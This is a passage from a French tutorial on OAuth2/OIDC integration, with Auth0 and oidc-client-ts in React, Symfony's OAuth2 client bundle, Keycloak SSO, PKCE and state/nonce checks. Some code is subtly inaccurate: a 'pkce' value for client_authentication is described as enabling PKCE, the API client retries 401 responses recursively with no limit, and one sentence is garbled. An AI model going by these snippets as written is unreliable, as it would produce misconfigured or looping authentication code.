<li>Allowed Logout URLs: <code>http://localhost:3000</code></li>
<li>Allowed Web Origins: <code>http://localhost:3000</code></li>
</list>
</step>
<step>Noter le Domain et Client ID</step>
</procedure>

### Configuration React avec Auth0

Auth0 fournit un SDK très bien fait pour React.

```bash
npm install @auth0/auth0-react
```

```javascript
// index.js - Configuration du provider Auth0
import React from 'react';
import ReactDOM from 'react-dom/client';
import {Auth0Provider} from '@auth0/auth0-react';
import App from './App';

const root = ReactDOM.createRoot(document.getElementById('root'));

root.render(
    <Auth0Provider
        domain="votre-tenant.eu.auth0.com"
        clientId="votre-client-id"
        authorizationParams={{
            redirect_uri: window.location.origin + '/callback',
            audience: 'https://api.monapp.com', // Pour accéder à votre API
            scope: 'openid profile email'
        }}
    >
        <App/>
    </Auth0Provider>
);
```

**Contexte** : Le composant `Auth0Provider` enveloppe toute votre application React et fournit un contexte
d'authentification accessible partout. Le paramètre `audience` est important : il indique que vous voulez un access
token pour votre API (pas juste un ID token).

```javascript
// components/LoginButton.js
import {useAuth0} from '@auth0/auth0-react';

function LoginButton() {
    const {loginWithRedirect, isAuthenticated, user, logout} =
        useAuth0();

    if (isAuthenticated) {
        return (
            <div>
                <img
                    src={user.picture}
                    alt={user.name}
                    style={{
                        borderRadius: '50%',
                        width: '40px'
                    }}
                />
                <span>Bonjour, {user.name}</span>
                <button onClick={() => logout({
                    logoutParams: {
                        returnTo: window.location.origin
                    }
                })}>
                    Déconnexion
                </button>
            </div>
        );
    }

    return (
        <button onClick={() => loginWithRedirect()}>
            Se connecter
        </button>
    );
}

export default LoginButton;
```

**Contexte** : Le hook `useAuth0()` donne accès à toutes les fonctions d'authentification. `loginWithRedirect()`redirige
vers la page de login Auth0, puis revient à votre app avec les tokens. L'objet `user` contient les informations du
profil (nom, email, photo).

```javascript
// hooks/useApi.js - Hook pour appeler l'API avec le token
import {useAuth0} from '@auth0/auth0-react';

function useApi() {
    const {getAccessTokenSilently} = useAuth0();

    const callApi = async (endpoint, options = {}) => {
        try {
            // Récupération automatique du token
            const token = await getAccessTokenSilently();

            const response = await fetch(
                `https://api.monapp.com${endpoint}`,
                {
                    ...options,
                    headers: {
                        ...options.headers,
                        Authorization: `Bearer ${token}`,
                    },
                }
            );

            if (!response.ok) {
                throw new Error(`API Error: ${response.status}`);
            }

            return await response.json();
        } catch (error) {
            console.error('API call failed:', error);
            throw error;
        }
    };

    return {callApi};
}

export default useApi;
```

**Contexte** : Ce hook personnalisé simplifie les appels API. `getAccessTokenSilently()` récupère un token valide (en
utilisant le refresh token si nécessaire) de manière transparente. Plus besoin de gérer manuellement les tokens dans
votre code.

### Rules et Hooks Auth0

Auth0 permet d'exécuter du code personnalisé à différents moments du flux d'authentification.

**Rules** : Code JavaScript exécuté après l'authentification réussie

```javascript
// Rule : Ajouter des métadonnées au token
function addUserMetadata(user, context, callback) {
    // Récupérer des infos depuis votre base de données
    const userId = user.user_id;

    // Simuler un appel API
    const userMetadata = {
        subscription: 'premium',
        company: 'Acme Inc',
        department: 'Engineering'
    };

    // Ajouter au namespace de votre app
    // (évite les conflits avec les claims standards)
    const namespace = 'https://monapp.com/';
    context.accessToken[namespace + 'subscription'] =
        userMetadata.subscription;
    context.accessToken[namespace + 'company'] =
        userMetadata.company;

    callback(null, user, context);
}
```

**Contexte** : Les Rules s'exécutent côté Auth0 après chaque login. Elles peuvent enrichir le token avec des données
métier (abonnement, rôle, équipe). Attention : tout ce que vous ajoutez au token sera visible côté client, donc pas de
données sensibles.

**Actions** : Nouvelle génération de Rules, plus modulaires

```javascript
// Action : Bloquer les utilisateurs non vérifiés
exports.onExecutePostLogin = async (event, api) => {
    if (!event.user.email_verified) {
        api.access.deny(
            'Veuillez vérifier votre email avant de vous connecter.'
        );
    }

    // Ajouter un rôle basé sur le domaine email
    const emailDomain = event.user.email.split('@')[1];

    if (emailDomain === 'monentreprise.com') {
        api.accessToken.setCustomClaim(
            'https://monapp.com/role',
            'employee'
        );
    } else {
        api.accessToken.setCustomClaim(
            'https://monapp.com/role',
            'customer'
        );
    }
};
```

**Contexte** : Les Actions sont plus modernes et testables que les Rules. Elles permettent de bloquer un login (
`api.access.deny()`), d'enrichir les tokens, d'appeler des APIs externes, etc. Elles sont organisées en "flows" (
Post-Login, Pre-User Registration, etc.).

### Social Connections

Auth0 facilite grandement l'ajout de connexions sociales.

<procedure title="Activer Google Login" id="auth0-google">
<step>Dans le tableau de bord Auth0, aller dans "Authentication" → "Social"</step>
<step>Cliquer sur "Google"</step>
<step>
Saisir le Client ID et Secret de votre app Google Cloud
</step>
<step>Définir les scopes : <code>email</code>, <code>profile</code></step>
<step>Activer la connexion</step>
<step>Associer la connexion à votre application</step>
</procedure>

Dès que c'est activé, un bouton "Continue with Google" apparaît sur la page de login Universal.

---

## 10.6 Intégration OAuth2 avec Symfony

### Installation du bundle

```bash
composer require knpuniversity/oauth2-client-bundle
composer require league/oauth2-google # Pour Google
composer require league/oauth2-github # Pour GitHub
```

### Configuration

```yaml
# config/packages/knpu_oauth2_client.yaml
knpu_oauth2_client:
  clients:
    # Client Google
    google:
      type: google
      client_id: '%env(OAUTH_GOOGLE_ID)%'
      client_secret: '%env(OAUTH_GOOGLE_SECRET)%'
      redirect_route: connect_google_check
      redirect_params: { }
      scopes:
        - email
        - profile

    # Client générique pour Keycloak
    keycloak:
      type: generic
      provider_class:
        Stevenmaguire\OAuth2\Client\Provider\Keycloak
      client_id: '%env(OAUTH_KEYCLOAK_ID)%'
      client_secret: '%env(OAUTH_KEYCLOAK_SECRET)%'
      redirect_route: connect_keycloak_check
      redirect_params: { }
      scopes:
        - openid
        - profile
        - email
      # Configuration spécifique Keycloak
      provider_options:
        authServerUrl: 'http://localhost:8080'
        realm: 'mon-app'
```

**.env**

```bash
OAUTH_GOOGLE_ID=your-google-client-id
OAUTH_GOOGLE_SECRET=your-google-client-secret

OAUTH_KEYCLOAK_ID=symfony-api
OAUTH_KEYCLOAK_SECRET=your-keycloak-secret
```

**Contexte** : Cette configuration déclare deux clients OAuth2 : un pour Google (type prédéfini) et un pour Keycloak (
type générique). Le bundle va gérer automatiquement le flux OAuth pour vous.

### Contrôleur d'authentification

```php
// src/Controller/OAuthController.php
namespace App\Controller;

use KnpU\OAuth2ClientBundle\Client\ClientRegistry;
use League\OAuth2\Client\Provider\Exception\IdentityProviderException;
use Symfony\Bundle\FrameworkBundle\Controller\AbstractController;
use Symfony\Component\HttpFoundation\Request;
use Symfony\Component\HttpFoundation\Response;
use Symfony\Component\Routing\Annotation\Route;

class OAuthController extends AbstractController
{
    /**
     * Étape 1 : Redirection vers le provider
     */
    #[Route('/connect/google', name: 'connect_google_start')]
    public function connectGoogle(
        ClientRegistry $clientRegistry
    ): Response {
        // Redirige vers Google OAuth
        return $clientRegistry
            ->getClient('google')
            ->redirect(
                ['email', 'profile'], // scopes
                []
            );
    }
    
    /**
     * Étape 2 : Callback après authentification Google
     * Google redirige ici avec le code d'autorisation
     */
    #[Route('/connect/google/check', name: 'connect_google_check')]
    public function connectGoogleCheck(
        ClientRegistry $clientRegistry,
        Request $request
    ): Response {
        // Récupération du client Google
        $client = $clientRegistry->getClient('google');
        
        try {
            // Échange du code contre un access token
            // et récupération des infos utilisateur
            $googleUser = $client->fetchUser();
            
            // Infos disponibles
            $email = $googleUser->getEmail();
            $name = $googleUser->getName();
            $googleId = $googleUser->getId();
            $avatar = $googleUser->getAvatar();
            
            // TODO: Créer ou récupérer l'utilisateur en BDD
            // TODO: Authentifier l'utilisateur dans Symfony
            
            return $this->json([
                'email' => $email,
                'name' => $name,
                'google_id' => $googleId,
                'avatar' => $avatar,
            ]);
            
        } catch (IdentityProviderException $e) {
            // Erreur lors de l'authentification
            return $this->json([
                'error' => 'Authentication failed',
                'details' => $e->getMessage()
            ], 401);
        }
    }
}
```

**Contexte** : Ce contrôleur gère le flux OAuth en deux étapes. `connectGoogle()` initie le processus en redirigeant
vers Google. Google authentifie l'utilisateur, puis redirige vers `connectGoogleCheck()` avec un code. Le bundle échange
automatiquement ce code contre un token et récupère les informations utilisateur.

### User Provider personnalisé

Pour intégrer OAuth avec le système de sécurité Symfony, créez un User Provider.

```php
// src/Security/UserProvider/OAuthUserProvider.php
namespace App\Security\UserProvider;

use App\Entity\User;
use App\Repository\UserRepository;
use League\OAuth2\Client\Provider\ResourceOwnerInterface;
use Symfony\Component\Security\Core\User\UserInterface;
use Symfony\Component\Security\Core\User\UserProviderInterface;

class OAuthUserProvider implements UserProviderInterface
{
    public function __construct(
        private UserRepository $userRepository
    ) {}
    
    /**
     * Charge ou crée un utilisateur à partir des données OAuth
     */
    public function loadUserFromOAuth(
        ResourceOwnerInterface $resourceOwner,
        string $provider
    ): UserInterface {
        // ID unique fourni par le provider (Google, Keycloak, etc.)
        $providerId = $resourceOwner->getId();
        $email = $resourceOwner->getEmail();
        
        // Chercher l'utilisateur par provider + providerId
        $user = $this->userRepository->findOneBy([
            'oauthProvider' => $provider,
            'oauthProviderId' => $providerId,
        ]);
        
        // Si l'utilisateur n'existe pas, le créer
        if (!$user) {
            $user = new User();
            $user->setEmail($email);
            $user->setOauthProvider($provider);
            $user->setOauthProviderId($providerId);
            $user->setRoles(['ROLE_USER']);
            
            // Récupérer d'autres infos si disponibles
            if (method_exists($resourceOwner, 'getName')) {
                $user->setName($resourceOwner->getName());
            }
            
            $this->userRepository->save($user);
        }
        
        // Mettre à jour les infos à chaque connexion
        $user->setLastLoginAt(new \DateTime());
        $this->userRepository->save($user);
        
        return $user;
    }
    
    public function refreshUser(UserInterface $user): UserInterface
    {
        return $this->userRepository->find($user->getId());
    }
    
    public function supportsClass(string $class): bool
    {
        return User::class === $class;
    }
    
    public function loadUserByIdentifier(string $identifier): UserInterface
    {
        return $this->userRepository->find($identifier);
    }
}
```

**Contexte** : Ce User Provider fait le lien entre OAuth et le système d'utilisateurs Symfony. Il cherche l'utilisateur
dans la base de données. S'il n'existe pas, il le crée automatiquement avec les informations fournies par le provider
OAuth. Cela permet le "social login" où l'utilisateur n'a pas besoin de s'inscrire manuellement.

### Authenticator OAuth

```php
// src/Security/Authenticator/OAuthAuthenticator.php
namespace App\Security\Authenticator;

use App\Security\UserProvider\OAuthUserProvider;
use KnpU\OAuth2ClientBundle\Client\ClientRegistry;
use KnpU\OAuth2ClientBundle\Security\Authenticator\OAuth2Authenticator;
use Symfony\Component\HttpFoundation\RedirectResponse;
use Symfony\Component\HttpFoundation\Request;
use Symfony\Component\HttpFoundation\Response;
use Symfony\Component\Routing\RouterInterface;
use Symfony\Component\Security\Core\Authentication\Token\TokenInterface;
use Symfony\Component\Security\Core\Exception\AuthenticationException;
use Symfony\Component\Security\Http\Authenticator\Passport\Badge\UserBadge;
use Symfony\Component\Security\Http\Authenticator\Passport\Passport;
use Symfony\Component\Security\Http\Authenticator\Passport\SelfValidatingPassport;

class OAuthAuthenticator extends OAuth2Authenticator
{
    public function __construct(
        private ClientRegistry $clientRegistry,
        private OAuthUserProvider $userProvider,
        private RouterInterface $router
    ) {}
    
    public function supports(Request $request): ?bool
    {
        // Supporte uniquement la route de callback
        return $request->attributes->get('_route') === 
            'connect_google_check';
    }
    
    public function authenticate(Request $request): Passport
    {
        $client = $this->clientRegistry->getClient('google');
        $accessToken = $this->fetchAccessToken($client);
        
        return new SelfValidatingPassport(
            new UserBadge(
                $accessToken->getToken(),
                function() use ($accessToken, $client) {
                    $googleUser = $client->fetchUserFromToken(
                        $accessToken
                    );
                    
                    return $this->userProvider
                        ->loadUserFromOAuth($googleUser, 'google');
                }
            )
        );
    }
    
    public function onAuthenticationSuccess(
        Request $request,
        TokenInterface $token,
        string $firewallName
    ): ?Response {
        // Rediriger vers la page d'accueil après connexion
        return new RedirectResponse(
            $this->router->generate('app_home')
        );
    }
    
    public function onAuthenticationFailure(
        Request $request,
        AuthenticationException $exception
    ): ?Response {
        $message = strtr(
            $exception->getMessageKey(),
            $exception->getMessageData()
        );
        
        return new Response($message, Response::HTTP_FORBIDDEN);
    }
}
```

**Contexte** : Cet authenticator s'intègre dans le système de sécurité Symfony 6+. Il intercepte la route de callback
OAuth, échange le code contre un token, charge l'utilisateur, et authentifie la session Symfony. Le
`SelfValidatingPassport` indique que nous faisons confiance au provider OAuth (pas besoin de vérifier un mot de passe).

---

## 10.7 Intégration côté React

### Bibliothèques disponibles

Pour intégrer OAuth/OIDC dans React, plusieurs options s'offrent à vous :

**oidc-client-ts** : Bibliothèque générique, bas niveau, très configurable
**Auth0 SDK** : Si vous utilisez Auth0 (vu précédemment)
**react-oauth/google** : Spécifique pour Google uniquement
**Keycloak JS Adapter** : Pour Keycloak

Nous allons utiliser **oidc-client-ts** car il fonctionne avec n'importe quel provider OIDC.

```bash
npm install oidc-client-ts
```

### Configuration OIDC

```javascript
// src/auth/authConfig.js
import {UserManager, WebStorageStateStore} from 'oidc-client-ts';

// Configuration pour Keycloak
const config = {
    // URL de votre serveur OIDC
    authority: 'http://localhost:8080/realms/mon-app',

    // ID de votre client (configuré dans Keycloak)
    client_id: 'react-app',

    // URL de callback après authentification
    redirect_uri: window.location.origin + '/callback',

    // URL après logout
    post_logout_redirect_uri: window.location.origin,

    // Type de réponse (Authorization Code Flow)
    response_type: 'code',

    // Scopes demandés
    scope: 'openid profile email',

    // Stockage des tokens (attention à la sécurité)
    userStore: new WebStorageStateStore({
        store: window.sessionStorage
    }),

    // PKCE activé (sécurité pour SPA)
    client_authentication: 'pkce',

    // Renouvellement silencieux du token
    automaticSilentRenew: true,
    silent_redirect_uri: window.location.origin + '/silent-renew.html',

    // Métadonnées (optionnel, découverte automatique sinon)
    metadata: {
        issuer: 'http://localhost:8080/realms/mon-app',
        authorization_endpoint:
            'http://localhost:8080/realms/mon-app/protocol/openid-connect/auth',
        token_endpoint:
            'http://localhost:8080/realms/mon-app/protocol/openid-connect/token',
        userinfo_endpoint:
            'http://localhost:8080/realms/mon-app/protocol/openid-connect/userinfo',
        end_session_endpoint:
            'http://localhost:8080/realms/mon-app/protocol/openid-connect/logout',
    }
};

export const userManager = new UserManager(config);
```

**Contexte** : Cette configuration crée un `UserManager` qui gère tout le flux OIDC. L'URL `authority` pointe vers votre
serveur Keycloak. Le `response_type: 'code'` active le flux Authorization Code. PKCE est automatiquement ajouté pour
sécuriser le flux côté SPA.

### Context d'authentification

```javascript
// src/auth/AuthContext.js
import React, {
    createContext,
    useContext,
    useState,
    useEffect
} from 'react';
import {userManager} from './authConfig';

const AuthContext = createContext();

export function AuthProvider({children}) {
    const [user, setUser] = useState(null);
    const [loading, setLoading] = useState(true);

    useEffect(() => {
        // Charger l'utilisateur au démarrage
        userManager.getUser()
            .then(user => {
                if (user && !user.expired) {
                    setUser(user);
                }
                setLoading(false);
            })
            .catch(err => {
                console.error('Error loading user', err);
                setLoading(false);
            });

        // Écouter les changements d'utilisateur
        const handleUserLoaded = (loadedUser) => {
            setUser(loadedUser);
        };

        const handleUserUnloaded = () => {
            setUser(null);
        };

        const handleAccessTokenExpired = () => {
            console.log('Access token expired');
            // Le renouvellement automatique est géré par oidc-client
        };

        userManager.events.addUserLoaded(handleUserLoaded);
        userManager.events.addUserUnloaded(handleUserUnloaded);
        userManager.events.addAccessTokenExpired(
            handleAccessTokenExpired
        );

        // Cleanup
        return () => {
            userManager.events.removeUserLoaded(handleUserLoaded);
            userManager.events.removeUserUnloaded(handleUserUnloaded);
            userManager.events.removeAccessTokenExpired(
                handleAccessTokenExpired
            );
        };
    }, []);

    const login = () => {
        userManager.signinRedirect();
    };

    const logout = () => {
        userManager.signoutRedirect();
    };

    const value = {
        user,
        login,
        logout,
        loading,
        isAuthenticated: !!user,
    };

    return (
        <AuthContext.Provider value={value}>
            {children}
        </AuthContext.Provider>
    );
}

export function useAuth() {
    const context = useContext(AuthContext);
    if (!context) {
        throw new Error('useAuth must be used within AuthProvider');
    }
    return context;
}
```

**Contexte** : Ce Context React centralise la logique d'authentification. Il charge automatiquement l'utilisateur au
démarrage de l'app, écoute les événements du UserManager (chargement, déconnexion, expiration du token), et fournit des
méthodes simples (`login`, `logout`) à toute l'application.

### Page de callback

```javascript
// src/pages/Callback.js
import {useEffect} from 'react';
import {useNavigate} from 'react-router-dom';
import {userManager} from '../auth/authConfig';

function Callback() {
    const navigate = useNavigate();

    useEffect(() => {
        // Traiter la réponse OAuth (code → token)
        userManager.signinRedirectCallback()
            .then(user => {
                console.log('User authenticated:', user);

                // Rediriger vers la page d'origine ou l'accueil
                const returnUrl = user.state?.returnUrl || '/';
                navigate(returnUrl);
            })
            .catch(err => {
                console.error('Authentication error:', err);
                navigate('/error');
            });
    }, [navigate]);

    return (
        <div style={{
            display: 'flex',
            justifyContent: 'center',
            alignItems: 'center',
            height: '100vh'
        }}>
            <div>
                <h2>Authentification en cours...</h2>
                <p>Veuillez patienter</p>
            </div>
        </div>
    );
}

export default Callback;
```

**Contexte** : Cette page est affichée après la redirection depuis Keycloak. Le code d'autorisation est dans l'URL.
`signinRedirectCallback()` l'extrait, l'échange contre des tokens, et stocke l'utilisateur. Ensuite, on redirige vers la
page initialement demandée.

### Routes protégées

```javascript
// src/components/ProtectedRoute.js
import {Navigate} from 'react-router-dom';
import {useAuth} from '../auth/AuthContext';

function ProtectedRoute({children, requiredRole}) {
    const {isAuthenticated, user, loading} = useAuth();

    // Attendre le chargement
    if (loading) {
        return <div>Chargement...</div>;
    }

    // Non authentifié → rediriger vers login
    if (!isAuthenticated) {
        return <Navigate to="/login" replace/>;
    }

    // Vérifier le rôle si nécessaire
    if (requiredRole) {
        const roles = user?.profile?.roles || [];

        if (!roles.includes(requiredRole)) {
            return (
                <div>
                    <h1>Accès interdit</h1>
                    <p>
                        Vous n'avez pas les permissions nécessaires.
                    </p>
                </div>
            );
        }
    }

    // Authentifié et autorisé
    return children;
}

export default ProtectedRoute;
```

```javascript
// src/App.js
import {BrowserRouter, Routes, Route} from 'react-router-dom';
import {AuthProvider} from './auth/AuthContext';
import ProtectedRoute from './components/ProtectedRoute';
import Home from './pages/Home';
import Login from './pages/Login';
import Callback from './pages/Callback';
import Dashboard from './pages/Dashboard';
import AdminPanel from './pages/AdminPanel';

function App() {
    return (
        <AuthProvider>
            <BrowserRouter>
                <Routes>
                    <Route path="/" element={<Home/>}/>
                    <Route path="/login" element={<Login/>}/>
                    <Route path="/callback" element={<Callback/>}/>

                    {/* Route protégée simple */}
                    <Route
                        path="/dashboard"
                        element={
                            <ProtectedRoute>
                                <Dashboard/>
                            </ProtectedRoute>
                        }
                    />

                    {/* Route protégée avec vérification de rôle */}
                    <Route
                        path="/admin"
                        element={
                            <ProtectedRoute requiredRole="admin">
                                <AdminPanel/>
                            </ProtectedRoute>
                        }
                    />
                </Routes>
            </BrowserRouter>
        </AuthProvider>
    );
}

export default App;
```

**Contexte** : Le composant `ProtectedRoute` vérifie si l'utilisateur est authentifié avant d'afficher le contenu. Il
peut aussi vérifier les rôles (ici, on suppose que les rôles sont dans `user.profile.roles`, ce qui dépend de votre
configuration Keycloak).

### Appels API avec token

```javascript
// src/api/apiClient.js
import {userManager} from '../auth/authConfig';

/**
 * Client API qui ajoute automatiquement le token
 */
class ApiClient {
    constructor(baseURL) {
        this.baseURL = baseURL;
    }

    async request(endpoint, options = {}) {
        // Récupérer l'utilisateur (et donc le token)
        const user = await userManager.getUser();

        if (!user || user.expired) {
            throw new Error('User not authenticated');
        }

        // Construire la requête avec le token
        const url = `${this.baseURL}${endpoint}`;
        const config = {
            ...options,
            headers: {
                'Content-Type': 'application/json',
                ...options.headers,
                'Authorization': `Bearer ${user.access_token}`,
            },
        };

        const response = await fetch(url, config);

        // Gestion des erreurs
        if (response.status === 401) {
            // Token expiré ou invalide
            // Tenter un renouvellement silencieux
            await userManager.signinSilent();

            // Réessayer la requête
            return this.request(endpoint, options);
        }

        if (!response.ok) {
            throw new Error(`API Error: ${response.status}`);
        }

        return response.json();
    }

    get(endpoint) {
        return this.request(endpoint, {method: 'GET'});
    }

    post(endpoint, data) {
        return this.request(endpoint, {
            method: 'POST',
            body: JSON.stringify(data),
        });
    }

    put(endpoint, data) {
        return this.request(endpoint, {
            method: 'PUT',
            body: JSON.stringify(data),
        });
    }

    delete(endpoint) {
        return this.request(endpoint, {method: 'DELETE'});
    }
}

export const api = new ApiClient('https://api.monapp.com');
```

**Contexte** : Cette classe encapsule tous les appels API. Elle récupère automatiquement le token de l'utilisateur et l'
ajoute au header `Authorization`. Si le serveur renvoie un 401 (Unauthorized), elle tente un renouvellement silencieux
du token et réessaie la requête. C'est transparent pour le reste de votre code.

```javascript
// Utilisation dans un composant
import {useState, useEffect} from 'react';
import {api} from '../api/apiClient';

function UsersList() {
    const [users, setUsers] = useState([]);
    const [loading, setLoading] = useState(true);
    const [error, setError] = useState(null);

    useEffect(() => {
        api.get('/users')
            .then(data => {
                setUsers(data);
                setLoading(false);
            })
            .catch(err => {
                setError(err.message);
                setLoading(false);
            });
    }, []);

    if (loading) return <div>Chargement...</div>;
    if (error) return <div>Erreur : {error}</div>;

    return (
        <ul>
            {users.map(user => (
                <li key={user.id}>{user.name}</li>
            ))}
        </ul>
    );
}
```

### Gestion de l'expiration et stockage sécurisé

> **Attention** : Stocker des tokens dans `localStorage` ou `sessionStorage` expose à des attaques XSS (Cross-Site
> Scripting).

**Solutions plus sécurisées :**

1. **Memory storage** : Stocker les tokens uniquement en mémoire (variable JavaScript)
    - Avantage : Pas accessible par du code malveillant injecté
    - Inconvénient : Perdu au rafraîchissement de page

2. **HttpOnly cookies** : Stocker les tokens dans des cookies sécurisés
    - Avantage : Pas accessible par JavaScript
    - Inconvénient : Nécessite une logique backend

3. **Session Storage avec courte durée** : Compromis acceptable pour des applications à faible risque

```javascript
// Configuration avec memory storage
const config = {
    // ... autres paramètres
    userStore: new WebStorageStateStore({
        store: window.sessionStorage // ou mieux : in-memory store
    }),

    // Token refresh automatique toutes les 5 minutes
    automaticSilentRenew: true,

    // Access token court (15 minutes)
    accessTokenExpiringNotificationTime: 60, // notification 1min avant
};
```

---

## 10.8 Single Sign-On (SSO)

### Qu'est-ce que le SSO ?

Imaginez un campus universitaire avec plusieurs bâtiments : la bibliothèque, le restaurant, le gymnase, les salles de
cours. Sans SSO, vous auriez besoin d'un badge différent pour chaque bâtiment, et vous devriez montrer votre pièce
d'identité à chaque entrée.

Avec le SSO, vous montrez votre carte d'étudiant une seule fois à l'accueil principal, et on vous donne un badge qui
fonctionne partout sur le campus. Vous circul</ librement entre les bâtiments sans vous réidentifier.

**Le SSO (Single Sign-On)** permet exactement cela : s'authentifier une fois et accéder à plusieurs applications sans se
reconnecter.

### SSO avec Keycloak

Keycloak gère le SSO nativement. Voici comment cela fonctionne :

```plantuml
@startuml
actor Utilisateur as U
participant "App 1\n(React)" as A1
participant "App 2\n(Admin)" as A2
participant "Keycloak" as KC

U -> A1 : Visite App 1
A1 -> KC : Redirection login
KC -> U : Page de login
U -> KC : Login + password
KC -> U : Session créée
KC -> A1 : Token + ID Token
A1 -> U : Page d'accueil App 1

== 10 minutes plus tard ==

U -> A2 : Visite App 2
A2 -> KC : Redirection login
KC -> KC : Session déjà active !
KC -> A2 : Token + ID Token\n(SANS demander login)
A2 -> U : Page d'accueil App 2

note right
Pas de nouveau login demandé,
car la session Keycloak existe déjà
end note
@enduml
```

**Comment ça marche ?**

Keycloak maintient une session côté serveur. Quand vous vous connectez à l'App 1, une session est créée. Quand vous
allez sur l'App 2 (qui utilise le même Keycloak), celle-ci vérifie s'il existe déjà une session active, et si oui, vous
authentifie automatiquement.

### Configuration SSO multi-applications

<procedure title="Configurer le SSO" id="configure-sso">
<step>
Dans Keycloak, créer plusieurs clients pour vos applications :
<list>
<li><code>react-app</code> (frontend React)</li>
<li><code>admin-panel</code> (panel admin)</li>
<li><code>mobile-app</code> (app mobile)</li>
</list>
</step>
<step>
S'assurer que tous les clients utilisent le même realm (<code>mon-app</code>)
</step>
<step>
Configurer les redirect URIs pour chaque client
</step>
<step>
Activer "SSO Session Idle" et "SSO Session Max" dans les paramètres du realm
</step>
</procedure>

```yaml
# Paramètres du Realm pour contrôler les sessions SSO
SSO Session Idle: 30 minutes
# Durée d'inactivité avant expiration de session

SSO Session Max: 10 heures
# Durée maximale d'une session, même active

Client Session Idle: 30 minutes
# Durée d'inactivité par client

Client Session Max: 10 heures
# Durée max par client
```

**Contexte** : Ces paramètres définissent combien de temps une session SSO reste active. Si l'utilisateur est inactif
pendant 30 minutes, il devra se reconnecter. Après 10 heures, même s'il est actif, il devra se réauthentifier (
sécurité).

### SAML vs OAuth/OIDC pour le SSO

Il existe deux grands standards pour le SSO :

**SAML** (Security Assertion Markup Language)

- Standard ancien (années 2000)
- Basé sur XML
- Utilisé dans les grandes entreprises (SAP, Salesforce)
- Complexe à mettre en œuvre

**OAuth 2.0 / OIDC**

- Standard moderne
- Basé sur JSON
- Plus simple
- Mieux adapté aux applications web et mobiles
- Supporté par tous les grands providers (Google, Microsoft, GitHub)

> **Conseil** : Pour de nouveaux projets, privilégiez OIDC. N'utilisez SAML que si vous devez vous intégrer à un système
> legacy qui l'impose.

### Implémentation SSO avec plusieurs applications

```javascript
// Configuration identique pour toutes les apps
// src/auth/authConfig.js (App 1, 2, 3...)
const config = {
    authority: 'http://localhost:8080/realms/mon-app',
    // Même realm pour toutes les apps

    client_id: 'react-app', // Ou 'admin-panel', 'mobile-app'

    redirect_uri: window.location.origin + '/callback',

    // IMPORTANT : prompt=none pour SSO silencieux
    extraQueryParams: {
        prompt: 'none'
        // Si session existe, pas de prompt login
    },

    scope: 'openid profile email',
};
```

**Contexte** : Le paramètre `prompt: 'none'` indique à Keycloak de ne pas afficher la page de login si une session
existe déjà. Si aucune session n'existe, Keycloak renverra une erreur, et vous pourrez alors rediriger l'utilisateur
vers le login.

```javascript
// Gestion du SSO silencieux
async function trySilentSSO() {
    try {
        // Tenter une authentification silencieuse
        const user = await userManager.signinSilent();
        console.log('SSO réussi :', user);
        return user;
    } catch (error) {
        // Pas de session SSO active
        console.log('Pas de session SSO, login requis');
        return null;
    }
}

// Utilisation au démarrage de l'app
useEffect(() => {
    trySilentSSO().then(user => {
        if (!user) {
            // Rediriger vers la page de login
            navigate('/login');
        }
    });
}, []);
```

**Contexte** : Au démarrage de l'application, on tente un `signinSilent()` pour vérifier s'il existe une session SSO
active. Si oui, l'utilisateur est authentifié automatiquement. Sinon, on l'envoie vers la page de login.

### Single Logout (SLO)

Le problème inverse du SSO : quand l'utilisateur se déconnecte, comment déconnecter toutes les applications ?

```javascript
// Déconnexion avec Single Logout
async function logout() {
    // Option 1 : Déconnexion avec redirection vers Keycloak
    // Keycloak fermera la session SSO
    await userManager.signoutRedirect();

    // Option 2 : Déconnexion en arrière-plan (backchannel)
    await userManager.revokeAccessToken();
    await userManager.removeUser();
}
```

**Contexte** : `signoutRedirect()` redirige vers Keycloak qui ferme la session SSO centrale. Toutes les autres
applications qui tentent un `signinSilent()` échoueront et demanderont un nouveau login.

Keycloak peut aussi notifier les applications connectées via **backchannel logout** (les apps écoutent un endpoint que
Keycloak appelle pour invalider les sessions).

---

## 10.9 Sécurisation avancée

### PKCE (Proof Key for Code Exchange)

Revenons à l'analogie du festival. Dans le flux OAuth classique, votre "billet" (code d'autorisation) pourrait être
intercepté par quelqu'un dans la foule et utilisé à votre place.

**PKCE** ajoute une couche de sécurité : au lieu de donner directement votre billet, vous donnez un **challenge** (un
hash cryptographique). Seul celui qui connaît le secret d'origine (le **verifier**) peut échanger le code contre le
bracelet (token).

```plantuml
@startuml
participant "SPA React" as SPA
participant "Keycloak" as KC

SPA -> SPA : Génère verifier aléatoire\n"abc123xyz"
SPA -> SPA : Calcule challenge\nSHA256(verifier) = "e3b0c..."

SPA -> KC : /authorize\n+ client_id\n+ code_challenge="e3b0c..."\n+ code_challenge_method="S256"

KC -> SPA : Redirection avec code="XYZ789"

SPA -> KC : /token\n+ code="XYZ789"\n+ code_verifier="abc123xyz"

KC -> KC : Vérifie :\nSHA256("abc123xyz") == "e3b0c..." ?

alt Vérification OK
    KC -> SPA : {access_token, id_token}
else Vérification échoue
    KC -> SPA : Erreur 401
end

@enduml
```

**Pourquoi c'est important ?**

Si un attaquant intercepte le `code`, il ne peut pas l'échanger contre un token car il ne connaît pas le`code_verifier`.
Seule l'application qui a généré le `code_challenge` peut compléter l'échange.

**Implémentation** : La plupart des bibliothèques OAuth modernes activent PKCE automatiquement pour les SPA.

```javascript
// oidc-client-ts active PKCE par défaut
const config = {
    // ...
    client_authentication: 'pkce', // Activé automatiquement pour SPA
};
```

### State et Nonce

**State** : Protection contre les attaques CSRF

Le paramètre `state` est un jeton aléatoire généré par votre app et passé dans la requête OAuth. Keycloak le renvoie tel
quel dans la réponse. Votre app vérifie que le `state` reçu correspond à celui envoyé.

```javascript
// Génération automatique par oidc-client
// Mais si vous le faites manuellement :
const state = crypto.randomUUID();
sessionStorage.setItem('oauth_state', state);

// Après callback
const receivedState = new URLSearchParams(
    window.location.search
).get('state');
const savedState = sessionStorage.getItem('oauth_state');

if (receivedState !== savedState) {
    throw new Error('State mismatch - possible CSRF attack');
}
```

**Nonce** : Protection contre les attaques par rejeu

Le `nonce` est inclus dans la requête OAuth et signé dans l'ID Token. Cela garantit que l'ID Token a bien été généré
pour cette requête spécifique.

```javascript
// Aussi géré automatiquement par oidc-client
const nonce = crypto.randomUUID();

// Le nonce est vérifié automatiquement lors du décodage du JWT
const idToken = jwt.decode(response.id_token);
if (idToken.nonce !== nonce) {
    throw new Error('Nonce mismatch');
}
```

### JWT Best Practices

Les JWT sont puissants mais peuvent être dangereux s'ils sont mal utilisés.

> **Règle n°1** : Ne jamais stocker de données sensibles dans un JWT

